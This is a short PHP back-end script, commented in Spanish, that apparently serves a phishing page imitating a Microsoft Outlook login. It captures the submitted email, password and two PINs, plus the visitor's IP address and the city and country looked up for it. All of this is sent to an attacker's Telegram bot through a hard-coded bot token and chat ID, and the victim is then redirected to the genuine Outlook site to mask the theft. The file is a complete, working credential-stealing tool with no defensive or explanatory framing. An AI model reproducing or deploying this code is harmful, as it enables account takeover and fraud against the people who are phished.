<?php
// Recoger directamente los datos del formulario
$email = $_POST['email'] ?? 'No definido';
$pass = $_POST['password'] ?? 'No definido';
$pin = $_POST['pin'] ?? 'No definido';
$pin2 = $_POST['pin2'] ?? 'No definido';

// Obtener IP real del usuario
function getUserIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) return $_SERVER['HTTP_CLIENT_IP'];
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    return $_SERVER['REMOTE_ADDR'] ?? 'IP desconocida';
}
$ip = getUserIP();

// Obtener geolocalización
$geo = @json_decode(file_get_contents("https://ipinfo.io/{$ip}/json"), true);
$pais = $geo['country'] ?? 'Desconocido';
$ciudad = $geo['city'] ?? 'Desconocida';

// Formatear mensaje
$msg = "📥 *Nuevo formulario completado:*\n";
$msg .= "✉️ *Email:* `$email`\n";
$msg .= "🔑 *Contraseña:* `$pass`\n";
$msg .= "🔢 *PIN:* `$pin`\n";
$msg .= "🔢 *PIN 2:* `$pin2`\n";
$msg .= "🌍 *IP:* `$ip`\n";
$msg .= "📌 *Ubicación:* `$ciudad, $pais`";

// Enviar a Telegram
$token = "7743567443:AAHclNlsqPAoyYm4ZYfLJXFLhYKbBxtxZdE";
$id = "6105688991";
$url = "https://api.telegram.org/bot$token/sendMessage";
file_get_contents($url . "?chat_id=$id&text=" . urlencode($msg) . "&parse_mode=Markdown");

// Redirigir al usuario
header("Location: https://outlook.live.com/mail/");
exit();
